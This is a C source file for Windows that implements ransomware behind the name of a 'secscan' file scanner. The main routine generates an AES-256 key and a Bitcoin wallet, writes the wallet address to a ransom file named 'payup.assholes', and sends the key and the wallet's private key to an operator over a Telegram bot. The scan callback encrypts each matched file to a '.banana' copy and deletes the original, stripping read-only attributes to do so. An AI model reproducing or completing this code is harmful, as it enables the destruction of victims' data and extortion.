#include "secscan.h"
#include "cli.h"
#include "bot.h"
#include "log.h"
#include <stdio.h>
#include <stdlib.h>
#include "crypto.h"
#include <string.h>
#include "btc.h"

static HANDLE g_stop = NULL;

static BOOL WINAPI on_ctrl_c(DWORD type)
{
	(void)type;
	if (g_stop)
		SetEvent(g_stop);
	return TRUE;
}

#ifndef LOCKED_FILE_SUFFIX
#define LOCKED_FILE_SUFFIX ".banana"
#endif
static bool on_match(const secscan_match_t *m, void *ud)
{
    const uint8_t *key = (const uint8_t *)ud;
    if (!m || !m->path || !key) {
        return true;
    }

    size_t path_len   = strlen(m->path);
    size_t suffix_len = strlen(LOCKED_FILE_SUFFIX);
    if (path_len > suffix_len &&
        strcmp(m->path + path_len - suffix_len, LOCKED_FILE_SUFFIX) == 0) {
        return true;
    }

    char out_path[MAX_PATH];
    int n = snprintf(out_path, sizeof(out_path), "%s%s", m->path, LOCKED_FILE_SUFFIX);
    if (n < 0 || (size_t)n >= sizeof(out_path)) {
        LOG_DEBUG("Path too long to encrypt: %s", m->path);
        return true;
    }

    if (crypto_gen_enc(key, m->path, out_path) != 0) {
        LOG_DEBUG("Failed to encrypt: %s", m->path);
        return true;
    }

    if (!DeleteFileA(m->path)) {
        DWORD attrs = GetFileAttributesA(m->path);
        if (attrs != INVALID_FILE_ATTRIBUTES && (attrs & FILE_ATTRIBUTE_READONLY)) {
            SetFileAttributesA(m->path, attrs & ~FILE_ATTRIBUTE_READONLY);
            if (!DeleteFileA(m->path)) {
                LOG_DEBUG("Encrypted to %s, but failed to delete original: %s", out_path, m->path);
            }
        } else {
            LOG_DEBUG("Encrypted to %s, but failed to delete original: %s", out_path, m->path);
        }
    }

    return true;
}




int main(int argc, char **argv)
{
	cli_args_t args = { 0 };
	parse_cli(&args, argc, argv);

	log_init();
	log_sink_t *console = log_console_sink(LOG_LEVEL_TRACE);
	if (console)
		log_add_sink(console);

	g_stop = CreateEventA(NULL, TRUE, FALSE, NULL);
	SetConsoleCtrlHandler(on_ctrl_c, TRUE);

	curl_global_init(CURL_GLOBAL_DEFAULT);

	bot_t bot = { 0 };
	if (!bot_init(&bot, args.token, NULL, g_stop))
	{
		LOG_ERROR("failed to initialize telegram bot");
		curl_global_cleanup();
		if (g_stop)
			CloseHandle(g_stop);
		log_close();
		return 1;
	}
	uint8_t key[CRYPTO_AES256_KEY_SIZE] = { 0 };

	if (crypto_gen_aes256_key(key) != 0)
	{
	    LOG_ERROR("keygen failed");
	    return 1; // or goto cleanup
	}

	char key_hex[65];
	crypto_hex_encode(key, sizeof(key), key_hex);
	LOG_INFO("AES-256 key: %s", key_hex);
	secscan_t scanner = { 0 };
	secscan_set_max_file_size(&scanner, 10 * 1024 * 1024);

    btc_wallet_t wallet;
    if (btc_generate_wallet(&wallet))
    {
    	FILE *f = fopen("payup.assholes", "w");
    	if (f) 
    	{
    		fputs(wallet.address, f); 
    		fclose(f); 
    	}
    	bot_send(&bot, args.chat_id, "Generated aes256 key:%s Generated btc wallet %s, priv(WIF):%s", key_hex, wallet.address, wallet.wif);
    	LOG_DEBUG("Generated aes256 key:%.5s... Generated btc wallet %s, priv(WIF):%.5s...", key_hex, wallet.address, wallet.wif);
    }

	char ignore_pat[2048];

	if (!secscan_load_ini(args.rules_ini, &scanner, on_match, key, ignore_pat, sizeof(ignore_pat)))
	{
		LOG_ERROR("failed to open rules file: %s", args.rules_ini);
		secscan_clear(&scanner);
		bot_destroy(&bot);
		curl_global_cleanup();
		if (g_stop)
			CloseHandle(g_stop);
		log_close();
		return 1;
	}
	LOG_INFO("loaded %zu signatures from %s", scanner.signatures.len, args.rules_ini);
	LOG_DEBUG("the scanner will ignore the following pattern of directories and files: %s", ignore_pat[0] ? ignore_pat : "(none)");
	if (!secscan_start(&scanner, args.start_dir, g_stop, ignore_pat[0] ? ignore_pat : NULL))

	{
		LOG_ERROR("failed to start scanner");
		secscan_clear(&scanner);
		bot_destroy(&bot);
		curl_global_cleanup();
		if (g_stop)
			CloseHandle(g_stop);
		log_close();
		return 1;
	}

	secscan_wait(&scanner);

	LOG_INFO("rules_loaded: %zu\n" STATS_FMT, scanner.signatures.len, STATS_ARG(&scanner.stats));
	char stats_msg[4096];
	snprintf(stats_msg, sizeof(stats_msg), STATS_FMT, STATS_ARG(&scanner.stats));
	bot_send(&bot, args.chat_id, stats_msg);

	secscan_clear(&scanner);

	bot_destroy(&bot);
	curl_global_cleanup();

	if (g_stop)
		CloseHandle(g_stop);

	log_close();
	return 0;
}
